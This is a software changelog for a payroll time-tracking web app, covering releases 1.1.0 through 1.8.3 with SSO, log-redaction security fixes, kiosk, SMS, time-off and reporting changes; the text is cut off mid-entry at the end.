# Changelog

All notable changes to **Vibe Payroll Time** are documented here.

Format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/);
versions follow [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [1.8.3] - 2026-12-07

### Changed

- **`@kisaesdevlab/vibe-auth` 1.0.28 → 1.0.30** (backend and frontend). When
  the identity provider is down, **Sign in with …** on `/firm` no longer ends
  on a 503 or a blank 502 page: the browser comes back to `/firm`, which says
  single sign-on is unavailable right now (local sign-in stays open in
  `both`). `/auth/status` now reports the IdP as unreachable while it is down,
  instead of "reachable" for six hours after the last discovery. A slow IdP no
  longer fails the sign-in at the callback: the token exchange, key fetch and
  userinfo wait `VIBE_OIDC_TIMEOUT_MS` (default 15 s) and retry once when
  there was no answer, and a sign-in that still fails says it took too long
  instead of "token invalid". The kiosk is unchanged. See `docs/sso.md`.
- **Appliance manifest:** `routing.logRedact.headers` lists
  `X-Kiosk-Device-Token` and `X-Kiosk-Employee-Session`, so the appliance's
  Caddy keeps the kiosk credentials out of its logs. This matches the
  Vibe-Appliance copy (`console/manifests/vibe-payroll.json`).

## [1.8.2] - 2026-12-07

### Security

- **Tokens and cookies no longer reach the logs.** The API's request log
  recorded every request and response header and the full URL. That
  included the SSO hand-off redirect's `Location` (`#sso_token=…&sso_refresh=…`:
  an access token and a 30-day refresh token), the `vibept_sso_admin` cookie
  in `Set-Cookie` and `Cookie`, the OIDC callback's `code` and `state`, and
  the kiosk `X-Kiosk-Device-Token` / `X-Kiosk-Employee-Session` headers. The bundled Caddy access log recorded
  the same URLs and `Location`, plus magic-link and password-reset `?token=`
  links. Both logs now redact those headers and write URLs and `Location`
  without their query string or fragment. Log files written before this
  release may still hold such values; delete or restrict them.

## [1.8.1] - 2026-12-07

### Fixed

- **Signing out of a single sign-on session ends it at once.** The session's
  access token kept working for up to 15 minutes after sign-out; only an
  identity-provider back-channel logout cut it off. `POST /auth/logout` and
  `GET /auth/oidc/logout` now drop the identity row and refresh chain and put
  the session's `sid` on the Vibe Auth revocation list, which `requireAuth`
  checks, so its access tokens stop working immediately. A sid-only
  back-channel logout now revokes them too. Only that session ends: other
  devices and a fresh sign-in keep working. Password and magic-link sessions
  and the kiosk are unchanged.

### Changed

- **`@kisaesdevlab/vibe-auth` 1.0.6 → 1.0.28** (backend and frontend). Single
  sign-on now binds each sign-in to the browser that started it (a short-lived
  `vibe_auth_login_*` cookie on the callback path): the callback must be
  opened in the same browser, on the same host, as the sign-in started. The
  cookie's `Secure` flag follows `COOKIE_SECURE`. Settings → Authentication →
  **Test connection** no longer signs out a SuperAdmin who signed in by SSO
  when the identity provider replaces its session (`rebindIdentity`). Once the
  appliance sets `VIBE_OIDC_CLIENT_ID`, the issuer, client ID/secret and (with
  `VIBE_AUTH_MODE`) the mode are read-only on the settings page. Safer
  `return_to` handling. See `docs/sso.md`.

## [1.8.0] - 2026-11-11

### Fixed

- **Replaced punches no longer count twice.** When a manual entry replaces a punch (for example "Didn't clock out" after an auto-clock-out), the punch is kept for the audit trail but was still counted on the Timesheets page and in the Time card, Hours by pay period, Hours by job and Overtime reports, inflating hours and inventing overtime. Those now skip it, as the weekly grid and payroll exports already did. Punch activity still lists it, flagged `superseded`.
- **Time card CSV no longer stops at the TOTAL row**, and the TOTAL row's Date column is blank on screen and in the PDF instead of "Invalid Date".

### Fixed — Employee QA pass

- **Timesheet on phones.** Each entry is a stacked card (type, hours, start →
  end, source, actions) instead of a table whose columns ran off-screen.
- **Timesheet times use the company timezone everywhere.** The Request fix and
  Add time dialogs, the timesheet rows, the supervisor edit form, Corrections,
  the weekly grid's week and "today", and the period header (which showed the
  day after the period ended) now agree with the server's company-tz days and
  pay periods. `TimesheetResponse` carries `companyTimezone`, `timeFormat` and
  inclusive `period.firstDay` / `period.lastDay`.
- **AI corrections** apply only what the user may do (approved entries and
  deletes are refused per call), honour the company AI switch on apply, and
  give the model the company timezone and today's date. The preview shows old
  → new times instead of JSON.
- **Rule gaps closed.** Correction requests are validated per type, one pending
  request per entry, and approval is one locked transaction that re-checks the
  entry. Punch edits refuse end-before-start, overlaps, future times and
  moving work onto a time-off code. Employees can't add worked time to a future
  day, and the approval lock covers the whole approved week, empty days included.
- **Offline punching.** Punches now reach the queue when the phone is offline,
  with the tap time; the queue survives sign-out and refresh failures; refused
  punches are shown instead of dropped; the punch page works on an offline cold
  start.
- **Employee screens.** HH:MM preference honoured on My time, My timesheet and
  the kiosk; the employee grid has its own route (`/my-timesheet/week`) outside
  the admin layout; dialogs are accessible and scroll on phones; changing your
  password keeps this device signed in; sign-in errors and "sign-in turned off"
  are shown; the notifications page lists only your employee companies.

### Added

- **Totals on Hours by pay period.** A TOTAL row at the bottom sums every hours column across employees (on screen, PDF and CSV). Overtime is each employee's own overtime added up, never recomputed on combined hours.
- **Employee departments.** An optional department on each employee (record, create form and CSV import, with suggestions from departments already in use; searchable on Employees). Hours by pay period groups by department with a SUBTOTAL row each, "No department" last, then the grand TOTAL. Migration `20261102000002_employee_department.js` adds `employees.department`.
- **Week-by-week navigation on Timesheets.** Previous / Next (by pay period, labelled "week" for weekly payroll) and Back to current week. The week is kept in the URL.

- **My requests** on My timesheet: the employee's correction requests with
  status and supervisor note (`GET /timesheets/my-correction-requests`).
- **Kiosk shows hours worked today after clock-out** (`todayWorkSeconds` on the
  clock-out response), in the company's time format.
- **Kiosk offline screen** instead of "Verification failed"; the kiosk doesn't
  queue punches. **Unpair** requires typing UNPAIR and revokes the tablet's
  token (`POST /kiosk/unpair`). A kiosk signs out any user session on the
  device.

### Changed

- **Employee direct edits follow the manual-entry mode.** In Override only and
  Disabled, an employee's own punch edits (including AI corrections) are refused
  with a pointer to Request fix.

## [1.7.0] - 2026-11-02

### Added

- **Printable weekly timesheets.** A **Print** button on the weekly grid, and **Print all** on the multi-employee grid (one page per employee). Each sheet has the hours grid, every time entry by day with clock times in the company timezone, and signature lines. Print-based, no server rendering.
- **Per-entry edit and delete on the weekly grid.** A cell's popover lists its entries; clicking a day's date lists every entry that day, breaks included. Supervisors and admins can edit; admins can delete. Manual entries are deleted through the manual-entry path, so the punches they replaced come back.
- **Admins can change approved entries.** On the weekly grid and on Timesheets, with a warning and a required reason. The change is audited and the entry keeps its approval.

- **Missing-time reminders.** A missing day is an expected work day (company default Mon–Fri, or the employee's own days) on or after the hire date, before today, with no work or time-off entry. **Timesheets → Missing time** lists who has missing days in the last or current pay period and sends reminders to the ones selected. With **Settings → Missing time → Remind automatically** on, an hourly job reminds employees the morning after a period ends (at the company's chosen hour), once a day until the days are filled, the period is approved or the per-period limit is reached, and emails company admins one summary each time. Employees without a sign-in, employees switched off on their record, and approved periods are skipped. New BullMQ queue `missing-time`; migration `20261102000001_missing_time_reminders.js` adds `company_settings.work_days` / `missing_time_reminders_enabled` / `missing_time_reminder_hour` / `missing_time_reminder_max`, `employees.work_days` / `missing_time_reminders_enabled`, and the `missing_time_reminders` log.
- **Hire date on the employee record.** Editable in the employee drawer; the API now returns `hiredAt` as a plain `YYYY-MM-DD`.

### Changed

- **Corrections queue shows the employee's name** instead of "Employee #id".

## [1.6.0] - 2026-10-22

### Added — Lunch prompt

- **Lunch question at clock-out.** Clocking out after 6 or more hours of unbroken
  work asks "Did you take lunch?" (30 minutes, 60 minutes, or worked through
  lunch) on both the kiosk and the personal-device punch page. A 30 or 60 minute
  answer splits the work entry around an unpaid break centred in the stretch
  (same shift and job, audited as `lunch_30` / `lunch_60`) and clocks the
  employee out; "worked through lunch" clocks out unchanged and is noted in the
  audit trail. The server refuses a deduction on a stretch under 6 hours.
- **Company setting `lunch_prompt_enabled`** (Settings, default on) turns the
  prompt off. A stale client's answer is ignored when it is off.

## [1.5.0] - 2026-10-20

### Added — Badge PNG

- **Download badge PNG.** The badge-issued dialog now offers a card-sized PNG
  (CR80, 3.375" x 2.125" at 300 dpi) with the company name, employee name,
  employee number and QR code, ready for a standard badge holder or card
  printer. Drawn in the browser (`lib/badge-card.ts`) because the raw badge
  payload is never stored server-side. The old QR-only download is kept as
  "Download QR only".

### Changed — Kiosk legibility

- **Kiosk buttons were dark-on-dark.** Enter, Clock in, Clock out, End break and
  Pair tablet used the shared primary style (slate-900) on the kiosk's slate-900
  background. The kiosk now has its own high-contrast buttons and fields
  (`pages/kiosk/kiosk-ui.tsx`): green for clock in / enter, red for clock out,
  bordered slate for secondary actions, underlined links, 56-64px tap targets
  and a visible focus ring.
- Larger, brighter text on the PIN keypad, employee menu, confirmation screen,
  badge scanner and pairing form; opaque error and warning boxes.

### Changed — Performance

- **Weekly grid no longer re-renders every second.** The "Saved 4s ago"
  ticker lived in the page and redrew the whole grid once a second (typing lag
  on slow tablets); it now lives in the indicator, and only while counting.
- **Smaller first load.** Admin, settings, report and grid pages load on
  demand, and the QR decoder (zxing) loads only on the kiosk, which preloads
  it so offline badge scanning still works. Employee and kiosk pages stay in
  the main bundle for offline use.
- **One query instead of two before every company-scoped request:** the
  membership check and the employee sign-in switch are a single join.
- **Indexes** (migration `20261019000007_performance_indexes.js`) for the
  per-request "which employee am I here" lookup, the punch page's 30-second
  "previous event" query, and the missed-punch reminder check.
- My timesheet loads company, settings and time-off codes in parallel;
  Settings → Time off reads its four types in one query.

### Fixed — Grid views drew a page inside a page

- The weekly grid and the all-employees grid render inside the company layout,
  which already supplies the top bar and page container, but each drew its own
  top bar and container again, so the header appeared twice. They now render
  as plain page content.

### Added — Time off from My timesheet

- **+ Time off** on the My timesheet list view opens a popup for date, type
  (the company's active PTO / Sick / Holiday / custom codes), hours and an
  optional note. Shown only when the company lets employees record their own
  time off (`timeOffSelfEntry` is now on the timesheet response) and has at
  least one time-off type turned on.

### Fixed — Sign-in texts going to the wrong phone

- **A link texted from an employee record could go to a different number.**
  The server ignored the record's phone and took the first number it found
  for the linked account: the account's own Preferences phone, or a verified
  phone on any of that person's employee records at any company. It now texts
  exactly the record's phone, and refuses (rather than finding another number)
  when the record has none. From a company's Team page it uses the person's
  employee record at that company, else their own Preferences number, and never
  another company's record. The Send link menu shows the number before
  sending.
- **Login page "text me a link" with a number on several accounts** picked
  one account arbitrarily. It now texts one link per account, each naming its
  account (masked email).

### Fixed — Appliance test SMS stuck disabled

- Appliance → SMS highlights Twilio by default, so an operator who filled in
  Twilio and saved never actually picked a provider, and **Send test SMS**
  stayed disabled ("Configure credentials above"). The test now uses the same
  fallback as real sends (whichever provider has complete credentials), and
  the page says when no provider is picked.

### Fixed — SMS delivery

- **Test SMS now reports the carrier's verdict.** Twilio accepting a message
  only means it was queued; carrier rejections arrive seconds later and were
  invisible. Both "Send a test SMS" buttons now wait up to 15 s for Twilio's
  final status and report _Delivered_, or the failure with its code and a hint
  (30034 unregistered A2P 10DLC number, 30007 carrier spam filter, 21608 trial
  account, 30003–30006 unreachable/landline, 30032 unverified toll-free).
- **Phone numbers are stored and sent as E.164.** New employees and CSV
  imports saved numbers as typed (`414-555-1212`); TextLinkSMS sends didn't
  add the `+1`, so its paired phone couldn't route them. Create/import now
  normalize, TextLinkSMS normalizes at send like Twilio, and migration
  `20261019000006_normalize_phone_numbers.js` converts stored employee and user
  numbers (unparseable ones are left for an admin).

### Added — Report PDFs

- Reports gain a **PDF** button: a real PDF built in the browser with jsPDF +
  jspdf-autotable (as in Vibe MyBooks), opened in a new tab. Letter size, with
  the company name, report title and period/filter line on top; a ruled table
  with only the columns shown on screen; TOTAL / TIME OFF rows in bold;
  landscape and smaller type for wide reports; report name, generated time
  and page numbers in every footer. No server-side rendering or headless
  Chromium. jsPDF loads only when a PDF is made.

### Fixed — Printing reports

- Print cut reports down to a narrow column with a scrollbar: the hidden
  sidebar still took its grid track. Printed reports now use the full page.

### Fixed — Overriding a punch to 0 hours

- The weekly grid refused 0 in the override popup, so a punched day couldn't be
  zeroed out. 0 on a punched cell now offers **Remove punches** to company
  admins (soft delete, kept in the audit trail) and **Request removal** to an
  employee on their own grid (a delete correction request; the punches go when
  approved). Supervisors are told only an admin can remove punches.
- 0 on a manual entry now removes it, bringing back any punches it replaced.
- Weekly grid cells carry `punchEntryIds`, the punches behind the cell.

### Added — "Add time" on My timesheet

- Employees can type in a shift they forgot to punch: date, clock-in and
  clock-out time, optional job, and a reason (a clock-out before the clock-in
  means the shift ran past midnight). Under the default `allowed`
  manual-entry policy it is saved straight away and audited as created by the
  employee; under `override_only` / `disabled`, or on a day with approved
  time, it goes to a supervisor as an add request. Overlapping shifts and
  clock-outs in the future are refused.
- **Approving an add request now creates the entry** (attributed to the
  reviewer). Previously approval only marked the request. The Corrections page
  shows such requests as a readable shift.
- The employee correction-request route now honours the sign-in switch.

### Added — Per-employee sign-in switch

- Employee record → Web login → **Allow sign-in**. Off closes this company
  to the person: it drops out of their session, company-scoped requests are
  refused, personal-device punching stops, and links can't be sent. Password,
  magic-link, single sign-on and refresh sign-in are refused once every
  company they belong to has them switched off. Kiosk punching, timesheets and
  the record itself are untouched. Admins can't switch off their own sign-in;
  SuperAdmins are never affected. Migration
  `20261019000005_employee_login_switch.js` (`employees.login_disabled_at`,
  `login_disabled_by`).

### Added — Time off (PTO, sick, holiday, unpaid)

- **Per-company time-off types.** Settings → Time off switches PTO, Sick,
  Holiday and Unpaid leave on or off. Each type is a job code marked as
  time off; switching one off archives the code and keeps every hour
  already recorded. Other kinds (bereavement, jury duty, …) are added on the
  Jobs page as time-off codes with a category and a paid/unpaid flag.
- **Who enters it.** "Employees can record their own time off" (on by
  default); off means supervisors and admins only.
- **Entry.** The weekly grid has a Time off section under the jobs, with
  worked and time-off totals shown separately. Time off is entered as hours,
  never punched, never supersedes a punch, and the note is optional.
- **Overtime.** Time off never counts toward FLSA overtime: 38 worked + 8 PTO
  is 46 paid hours and 0 OT.
- **Reports.** New _Time off by period_ (hours used per employee by type)
  and _Time off entries_ (every entry, who entered it, approval). Hours by
  pay period gains PTO / Sick / Holiday / Other / Unpaid / Paid total
  columns; the time card, hours by job and overtime reports show time off
  separately.
- **Payroll exports.** Gusto fills `pto_hours` / `holiday_hours` /
  `sick_hours`; Payroll Relief appends PTO / Sick / Holiday / Other paid
  leave columns after `PeriodEnd`; QBO gets one row per paid time-off code;
  the generic CSV gains `pto_hours`, `sick_hours`, `holiday_hours`,
  `other_time_off_hours`, `unpaid_hours`, `paid_time_off_hours` and
  `total_paid_hours`. Unpaid leave stays out of vendor exports.
- Timesheets, the multi-employee grid and the employee's own timesheet show
  time off alongside worked hours. No balances or accruals anywhere.
- Migration `20261019000004_time_off.js`: `jobs.is_time_off`,
  `jobs.time_off_category`, `jobs.is_paid`, and
  `company_settings.time_off_self_entry`. Nothing is seeded; existing
  companies see no change until they turn a type on.

### Fixed — SMS

- **A company's own Twilio settings were ignored.** Company settings have no
  provider picker, so on an appliance without an appliance-wide SMS provider
  every employee text resolved to "no provider" and was skipped. A company's
  own complete Twilio (or TextLinkSMS) credentials now win, then the
  appliance-wide provider. Personal phone verification (Preferences) falls
  back to the user's company provider the same way.
- **Twilio numbers and credentials are cleaned up.** The From number is
  normalized to E.164 on save (a Messaging Service SID `MG…` is accepted too)
  and again at send time, so `(414) 555-1212` no longer fails every send with
  21212; pasted Account SID / Auth Token whitespace is trimmed.
- **Errors say what to do.** Failed sends record Twilio's code plus a hint
  (e.g. 21608 "trial accounts can only text numbers verified in the Twilio
  console"). Employee phone verification no longer reports "code sent" when
  the send failed, and personal phone verification returns the provider's
  error instead of a 500.

### Fixed — UI

- **The Team page's "Send link" menu was cut off** by the table around it.
  The menu now opens above the page and flips upward near the bottom of the
  window.

### Added

- **Company test SMS**: Settings → Notifications → "Send a test SMS" sends
  through the provider that company's texts actually use
  (`POST /companies/:id/notifications/test-sms`).

## [1.4.0] — 2026-10-19

### Added — Personal-device punching across companies

- **One shift at a time.** Someone who works for more than one company can't
  clock in at a second company while still clocked in (or on break) at
  another: the clock-in answers 409 `open_shift_elsewhere` naming where they
  are. `/my-punch` shows "You're clocked in at Acme since 9:02 AM" with a
  button to go there. Kiosk punches aren't gated.
- **Remembers the company.** `/my-punch` and `/my-timesheet` open on the
  company the person is clocked in at, else the one they used last (per user,
  in this browser), instead of whichever sorts first.
- **Company name in the header** of `/my-punch` and `/my-timesheet`.
- **Last event time** on `/my-punch`: "Clocked in at 9:02 AM", "On break since
  12:01 PM" (with the clock-in time), or "Clocked out at 5:30 PM"; another
  day's time shows its date. `GET /punch/current` gains `shiftStartedAt` and
  `lastEndedAt`; new `GET /punch/open-shifts`.
- **Employees land on `/my-punch`** after sign-in: a user with no SuperAdmin,
  admin or supervisor role and an employee record skips the dashboard (and
  the Dashboard link).

### Changed — AI cards hide when AI is off

- The "Ask assistant" correction card and the support chat show only when AI
  is enabled for the company and something can answer (router, Ollama, or an
  API key). New `GET /companies/:id/ai/availability`, open to every member —
  the support chat previously read the admin-only settings, so employees and
  supervisors never saw it even with AI on.

### Added — Access groups

- **Appliance → Groups** (SuperAdmin): named groups that give the firm's
  staff access to companies in bulk. A group has members and companies, each
  company with a role; every member gets each company at that role and loses
  it when removed from the group, the company is removed from the group, or
  the group is deleted. Several groups granting the same company → the
  highest role wins.
- Grants are materialized into `company_memberships` as rows with
  `granted_by_group = true` (migration `20261019000003_access_groups.js`), so
  every existing permission check applies unchanged. A membership set
  directly on a company's Team page or the People page takes precedence for
  that company and is never touched by a group; removing it hands the
  company back to the group.
- Group-granted access shows as "via group" on the Team and People pages and
  can only be changed on the Groups page (editing or removing it there
  answers 409).

### Fixed — SMS sign-in links ignored the company's Twilio settings

- A sign-in or reset link sent by SMS to a user account only ever used the
  appliance-wide SMS provider, so with Twilio configured on a company (and
  not appliance-wide) every SMS link was skipped as "No appliance-level SMS
  provider configured" — while the login page and Send-link menu offered SMS
  because a company had it. Links now go through the provider of the company
  they were sent from (or the user's company), falling back to the
  appliance-wide one.

### Changed — Client-company sign-in links follow the company

- Under `oidc_only`, a sign-in or reset link an admin sends from a **client
  company's** Team or Employees page now works for a firm user who also
  belongs to that company (previously refused as "firm accounts sign in with
  single sign-on"). The link records the company (`magic_links.company_id`,
  migration `20261019000002_magic_links_company.js`) and consuming it
  re-checks that the company is still a client company and the person still
  belongs to it. Links sent from the internal company or the appliance-wide
  People page, and self-service links, keep the firm rule.

## [1.3.0] — 2026-10-19

### Upgrade notes

- Run migrations (`20261019000001_remove_licensing.js` drops the license
  columns). `LICENSING_ENFORCED`, `LICENSE_PUBKEY_PEM` and
  `LICENSE_PORTAL_HEARTBEAT_URL` are no longer read; remove them at leisure.
- Appliance ingress: add `/firm` to the public paths (the in-tree
  `.appliance/manifest.json` already lists it). Firm staff sign in with SSO
  at `/firm`; `/login` is local-only.

### Changed — License is now MIT

- **The project is MIT-licensed** (`LICENSE`), replacing PolyForm Internal
  Use 1.0.0. `LICENSE-COMMERCIAL.md` is gone; every source file's header is
  now `Copyright 2026 Kisaes LLC` + `SPDX-License-Identifier: MIT`.

### Removed — License enforcement

- The in-app licensing feature: the enforcement middleware (402
  `license_expired`), license upload/status routes, the License card on
  **Appliance → Settings** and the license banner/page, the daily
  `license-heartbeat` job, and the `LICENSING_ENFORCED` /
  `LICENSE_PUBKEY_PEM` / heartbeat env vars. Migration
  `20261019000001_remove_licensing.js` drops the license columns.
  `companies.is_internal` stays — it marks the firm's own company.

### Changed — Single sign-on is for firm users only

- Vibe Auth now covers only the firm's users: SuperAdmins and staff of the
  internal company. Client-company admins, supervisors and employees sign in
  with password or emailed link in every mode, `oidc_only` included; the SSO
  callback refuses them without linking an identity or syncing a role
  (`login_failure` / `sso_client_company_user`). Role sync and just-in-time
  provisioning write only the internal company's membership, in either
  `TENANT_MODE`. Under `oidc_only` a firm user's password is refused only
  after it verifies, and link requests answer 204 without sending.
- **SSO moved to its own page, `/firm`.** `/login` shows only email /
  password and link sign-in, in every mode, so client-company users never see
  an identity-provider button. `/firm` carries the SSO button (and the local
  forms while the mode allows), is the engine's `loginPath`, and is where the
  SSO hand-off lands. Add `/firm` to the appliance's public paths.

## [1.2.0] — 2026-10-05

### Added — Punch location (opt-in)

- **Per-company `punch_location_mode`** (`off` default / `optional` /
  `required`) under **Settings → Punch rules**. When on, the personal-device
  PWA asks the browser for one GPS fix at the moment of each punch and sends
  it with the request; the same fix rides in the offline queue payload.
- **`time_entries` gains `started_{lat,lng,accuracy_m,location_status}` and
  `ended_*`** (migration `20261005000001_punch_location.js`). Status is
  `captured`, `denied`, `unavailable`, or `missing`; NULL means never asked.
- **Attribution only.** The server never rejects or moves a punch for its
  location. `required` is enforced by the PWA refusing to send; a silent
  omission is stored as `missing`. Kiosk, admin-created, and cron-closed
  entries never carry a location.
- **Visible on the timesheet** (📍 in / 📍 out badges linking to OpenStreetMap,
  "no location" when a fix was asked for and not produced) and in the **Punch
  activity** report (Start location / End location columns, `no-location`
  flag, included in the "Exceptions only" filter). Not in payroll exports.
- **Audit trail**: the create row carries `startedLocation`; closing a row
  writes an `ended_location` audit row.
- `GET /api/v1/punch/current` now returns `punchLocationMode` so the PWA knows
  whether to ask.
- Scope note: `CLAUDE.md` non-goals now read "geofencing" rather than "GPS".
  Geofencing, photo, biometric and device-binding remain out of scope.

## [1.1.1] — 2026-10-03

### Changed — Single sign-on

- **`@kisaesdevlab/vibe-auth` 1.0.6**, pinned exactly in both workspaces.
- **Refused role changes are audited as refused.** When IdP role sync would
  demote the last SuperAdmin, `auth_events` now records
  `vibe.auth.role.changed` with `refused: true` instead of a change that
  never happened.
- **Break-glass `status` and `verify`.** `status` reports `admin` / `ready`;
  the new `verify` lets the Vibe Appliance check its stored break-glass
  password against the database (after a restore) before allowing
  `oidc_only`. Verification never counts as a sign-in.
- The break-glass address is handed to the engine explicitly, so the
  package's new `vibe-breakglass@vibe-auth.local` default never applies.
- Boot logs whether the identity provider was reachable on first discovery.
- `.appliance/manifest.json`: `sso.recreate` (only the API restarts on
  register / rotate / mode change) and `sso.minBroker: "1.0.4"` (older
  brokers refuse every first sign-in while MFA-by-AMR is required).

## [1.1.0] — 2026-09-22

### Added — Single sign-on (Vibe Auth)

- **Sign in through the firm's identity provider** via the shared
  `@kisaesdevlab/vibe-auth` package (OIDC Authorization Code + PKCE). Three
  modes — `local` (default, nothing changes), `both`, `oidc_only` — set from
  the new **Appliance → Authentication** page, the Vibe Appliance console, or
  `VIBE_AUTH_MODE`. Operator guide: [`docs/sso.md`](docs/sso.md).
- **Staff realm only.** The kiosk realm (device token + PIN / QR badge) is
  untouched in every mode; the engine handles only `/auth/*` and kiosk
  traffic never passes through it.
- **Group → role mapping onto the two-layer role model**, explicit rather than
  the package's default guess (which would have made every `vibe-partner` an
  appliance SuperAdmin): `vibe-admin`/`vibe-it` → `super_admin`,
  `vibe-partner` → `company_admin`, `vibe-manager` → `supervisor`,
  `vibe-staff` → `employee`. Re-synced on every sign-in; **the last
  SuperAdmin is never demoted** by it.
- **Sessions are the same tokens a password login mints**, handed to the SPA on
  the URL fragment (`#sso_token=…&sso_refresh=…`, never a query string, never
  logged). SSO access tokens carry a `sid` claim that survives refresh
  rotation (`refresh_tokens.sso_sid`).
- **IdP back-channel logout works on stateless tokens.** `requireAuth` now
  checks a revocation list on every request (one primary-key read); a
  signed-out user's access token dies on its next use instead of living out
  its 15 minutes, and their refresh tokens are revoked.
- **Break-glass account** `vibe-breakglass` — a local SuperAdmin that still
  signs in (at `/login/local`, by password) under `oidc_only` when the IdP is
  down. Provisioned by the package CLI inside the API container; every use
  is audited (`vibe.auth.breakglass.used`). The login schema admits that bare
  username as its one non-email identifier.
- **An SSO-provisioned account cannot mail itself a local password.**
  Self-service login links and password resets skip accounts with
  `users.sso_provisioned_at` set (same silent 204). An admin can still grant
  one deliberately by sending a reset link.
- **Provisioning waits for first-run setup.** Break-glass and just-in-time
  account creation refuse until `/setup` has run — a SuperAdmin row created
  into an empty database would otherwise lock the setup wizard for ever.
- Under `oidc_only`: password login (except break-glass), login-link and
  password-reset requests, link consumption, and the three admin "send link"
  actions all return `403 local_login_disabled`.
- SSO events land in `auth_events` under the package's `vibe.auth.*` names.
  A client secret saved in the settings page is AES-256-GCM-wrapped with
  `SECRETS_ENCRYPTION_KEY`.
- Migration `20260920000001_vibe_auth`: package tables (`auth_identities`,
  `auth_settings`, `auth_revocations`), `auth_sessions_oidc`,
  `refresh_tokens.sso_sid`, `users.sso_provisioned_at`.

### Changed

- **Routing: the SSO engine's paths go to the API one by one**
  (`/auth/oidc/*`, `/auth/status`, `/auth/me`, `/auth/settings[/*]`) in both
  Caddyfiles, the Vite dev proxy, and the appliance manifest — deliberately
  not `/auth/*`, because the SPA owns `/auth/magic` and `/auth/reset`.
- **Image builds need a `NODE_AUTH_TOKEN` BuildKit secret** (the package is
  private on GitHub Packages); CI passes `GITHUB_TOKEN` with `packages: read`.
  See `docs/sso.md` § Building.
- `.appliance/manifest.json`: corrected stale ports / upstreams / migrate
  command / slug, added `requires: ["identity"]`, `routing`, and `sso` blocks.

### Fixed

- `backend/src/db/migrate.ts` now runs migrations when executed directly. The
  appliance manifest's one-shot migrate command invoked it that way, and it
  silently did nothing (masked by `MIGRATIONS_AUTO=true`).

### Added — Account recovery: password reset + admin-initiated invite/resend

- **Self-service password reset.** `POST /auth/password-reset/request` and a
  **Forgot your password?** entry on the login page. The link lands on
  `/auth/reset`, which exchanges the token for a session and then requires a
  new password before releasing the user into the app. Closes the gap where
  the `password_reset` notification template, `auth_events` types, and
  log-redaction rules all existed but nothing minted the token.
- **Admin "Send link" on every member row.** Sends or re-sends a sign-in link
  or a password reset over email or SMS, surfaced on **Team** and
  **Appliance → People**. Backed by
  `POST /companies/:companyId/memberships/:membershipId/send-link`
  (CompanyAdmin, scoped to that company's memberships) and
  `POST /admin/users/:userId/send-link` (SuperAdmin, any account).
- **Invite without choosing a password.** `inviteMembership` accepts
  `sendInvite: true` and creates the account with a hash of 32 random bytes
  nobody ever learns; the new member sets their own via the emailed link.
  Previously an admin had to invent a password, read it out loud, and had no
  way to re-send it.
- **Employee-record surfaces**, so none of this requires knowing that logins
  live on a separate Team page:
  - **Add employee** grows a _Web login invite_ section — checkboxes to email
    and/or text a sign-in link on creation. Both default off; kiosk-only staff
    are still the default.
  - The employee drawer grows a **Web login** panel: **Send link** when an
    account exists, **Create login & email/text link** when it doesn't, and a
    plain explanation when there's no email to key an account on.
  - `POST /companies/:companyId/employees/:employeeId/send-link` backs both.
    With `createLogin: true` it provisions the account through
    `inviteMembership` (so the employee↔user link heals in the same
    transaction) and then sends. It refuses without an email, refuses for
    terminated employees, and refuses to provision at all unless `createLogin`
    is explicit — granting web access is never a side effect of "send".

### Changed

- `magic_links` gains `purpose` (`login` | `password_reset`, default `login`)
  and `initiated_by_user_id`. One token lifecycle now backs passwordless login,
  password reset, and admin-initiated sends — reset is a magic link whose
  landing page forces a password change, so there is no second token system to
  keep in sync. Reset TTL is 30 minutes (matching what the template has always
  promised); login stays at 15.
- The 3-per-hour rate limit now counts **self-service requests only** (new
  partial index `magic_links_selfservice_rate_idx`). An admin re-sending an
  invite can no longer exhaust that person's own recovery budget. Login and
  reset share the one bucket, so alternating endpoints can't double the ceiling.
- Admin-initiated sends report real delivery outcomes (masked address plus the
  skip reason) instead of the anti-enumeration silence the public endpoints
  keep — the caller is authenticated and looking at the account, so there's
  nothing to enumerate.
- **Admin-initiated SMS now accepts an unverified number** on an active
  employee record, returning `phoneUnverified: true` so the UI warns about
  typos. A new hire can't verify a phone until they can sign in, and the text
  is how they sign in, so the previous rule made the main use case impossible.
  Self-service SMS is unchanged and still requires verification — there the
  number is the lookup key, which is a different threat model entirely. See
  `docs/security.md`.

### Fixed

- **Magic link by SMS never reached employees.** When the lookup matched a
  number on `employees.phone`, the dispatcher was handed `users.phone` — almost
  always NULL for an hourly employee — so the send was skipped with "no phone
  on file". The matched number is now what gets used.

### Added — MIG-7: Vibe AI Router as an option (dual-mode)

- **`VIBE_AI_MODE=router`** sends all AI traffic (NL corrections, support chat)
  through the appliance's Vibe AI Router: the app stops choosing providers and
  models — task classes + router policy decide — and scrubbing, budgets, audit,
  and cost tracking move to the router console. `direct` (default) is the
  standalone single-install behavior, unchanged. No silent cross-mode fallback;
  router mode without `VIBE_AI_ROUTER_URL` + `VIBE_AI_TOKEN` refuses to boot.
- Task classes `payroll_nl_correction` (requires tools) and
  `payroll_support_chat` register idempotently at boot in router mode and start
  `local_only` on the router (SSNs + wages stay on the appliance until an admin
  explicitly widens them).
- In router mode the NL-correction feature no longer requires an Anthropic key —
  any tool-capable model the router policy assigns works, including local ones.
- Company AI settings show a "Managed by Vibe AI Router" banner (provider/model/
  key fields inert) while router mode is active; the company-level AI on/off
  switch and daily correction limits still apply in both modes.
- Vendored `@kisaes/vibe-ai-client` 0.2.0 (single dependency-free file).

### Added — Phase 14.1: Appliance compatibility (PR 1)

- **`/api/v1/ping`**: cheapest possible liveness probe — no DB, no Redis,
  no service touch. Used by upstream load balancers (Caddy, HAProxy in
  the appliance) to answer "is this Node process up?" without coupling
  that signal to dependency health. `/health` and `/health/ready`
  retain their pre-Phase-14 semantics.
- **`PUBLIC_URL` env var**: canonical public origin embedded in
  outbound URLs (magic-link emails, payroll-export downloads,
  password resets). When set, wins over the request's host header so
  emails point at the customer-facing domain even when the API is
  reached through an internal Caddy/Tailscale hop. Falls back to the
  first `ALLOWED_ORIGIN` entry when blank.
- **`ALLOWED_ORIGIN` accepts regex entries**: each comma-separated
  entry can be a literal origin or a slash-delimited regex
  (e.g. `/^https:\/\/.*\.tailnet\.ts\.net$/`) so a single value
  covers a Tailscale tailnet without rebuilding on every device join.
- **BullMQ + Redis 7 background jobs**: the four cron-style jobs
  (auto-clockout, missed-punch, license-heartbeat, retention-sweep)
  migrated from in-process node-cron to BullMQ queues. Standalone
